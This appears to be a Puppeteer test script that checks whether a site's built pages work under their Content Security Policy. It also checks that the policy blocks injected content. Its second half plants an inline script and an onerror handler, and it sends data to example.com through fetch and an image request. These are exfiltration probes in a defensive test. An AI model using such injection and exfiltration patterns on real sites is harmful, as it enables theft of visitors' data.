// Does every built page do its work under its policy (tools/policy.mjs), with every file there and no error, and does the
// policy stop what it is there to stop? Runs on GitHub for every change, on the site as it is published:
//   npm run build; node checks/serve.mjs & node checks/policy.mjs [page ...]
import { createRequire } from "node:module";
import { readdirSync } from "node:fs";
import { sleep } from "./visit.mjs";
const puppeteer = createRequire(process.env.SHOTS ?? "E:/chandan/.tools/shots/")("puppeteer-core");
const BASE = process.env.BASE ?? "http://127.0.0.1:3210/";
const pages = readdirSync(process.env.OUT ?? "out", { recursive: true })
  .map((f) => f.replaceAll("\\", "/"))
  .filter((f) => /(^|\/)index\.html$/.test(f) && !/404|_not-found/.test(f))
  .map((f) => f.replace(/index\.html$/, ""))
  .filter((f) => process.argv.length < 3 || process.argv.includes(f.replace("/", "") || "home"));

const browser = await puppeteer.launch({ executablePath: process.env.CHROME ?? "C:/Program Files (x86)/Microsoft/Edge/Application/msedge.exe", headless: true, args: process.platform === "win32" ? ["--use-angle=d3d11", "--ignore-gpu-blocklist"] : ["--enable-unsafe-swiftshader"] });
let wrong = 0;
for (const path of pages) {
  const page = await browser.newPage();
  const faults = [];
  const stopped = [];
  await page.exposeFunction("__stopped", (what) => stopped.push(what));
  await page.evaluateOnNewDocument(() => addEventListener("securitypolicyviolation", (e) => globalThis.__stopped(`stopped: ${e.effectiveDirective} ${e.blockedURI}`)));
  page.on("pageerror", (e) => faults.push(`error: ${e}`));
  page.on("console", (m) => m.type() === "error" && !m.text().startsWith("Failed to load") && faults.push(`console: ${m.text()}`));
  page.on("response", (r) => r.status() >= 400 && faults.push(`not there: ${r.url()}`));
  page.on("requestfailed", (r) => r.failure()?.errorText !== "net::ERR_ABORTED" && faults.push(`not loaded: ${r.url()}`));
  await page.setViewport({ width: 1440, height: 900 });
  await page.goto(BASE + path, { waitUntil: "load" });
  await sleep(1500);
  for (let i = 0; i < 12; i++) {
    await page.mouse.wheel({ deltaY: 900 });
    await sleep(150);
  }
  for (const b of (await page.$$("main button:not([disabled])")).slice(0, 6)) {
    await b.evaluate((e) => e.click());
    await sleep(150);
  }
  const theme = await page.evaluate(() => document.documentElement.dataset.theme);
  if (!theme) faults.push("the script that sets the theme didn't run");
  const own = [...faults, ...stopped];

  // and now somebody gets something into the page
  const before = stopped.length;
  const came = await page.evaluate(async () => {
    const script = document.createElement("script");
    script.textContent = "globalThis.planted = true";
    document.body.append(script);
    const broken = document.createElement("img");
    broken.setAttribute("onerror", "globalThis.byHandler = true");
    broken.src = "data:image/png;base64,AAAA";
    document.body.append(broken);
    const away = await fetch("https://example.com/?text=secret", { mode: "no-cors" }).then(() => true, () => false);
    const picture = await new Promise((r) => {
      const i = new Image();
      i.onload = () => r(true);
      i.onerror = () => r(false);
      i.src = "https://example.com/pixel.png?text=secret";
    });
    await new Promise((r) => setTimeout(r, 300));
    return { script: !!globalThis.planted, handler: !!globalThis.byHandler, away, picture };
  });
  for (const [what, did] of Object.entries(came)) if (did) own.push(`not stopped: ${what}`);
  if (stopped.length - before < 4) own.push(`only ${stopped.length - before} of 4 planted things were reported as stopped`);
  console.log(`${own.length ? "✗" : "✓"} /${path} (${theme})`);
  for (const f of new Set(own)) console.log(`    ${f}`);
  wrong += own.length;
  await page.close();
}
await browser.close();
console.log(wrong ? `${wrong} wrong` : `the policy lets all ${pages.length} pages work and stops what was planted`);
process.exit(wrong ? 1 : 0);
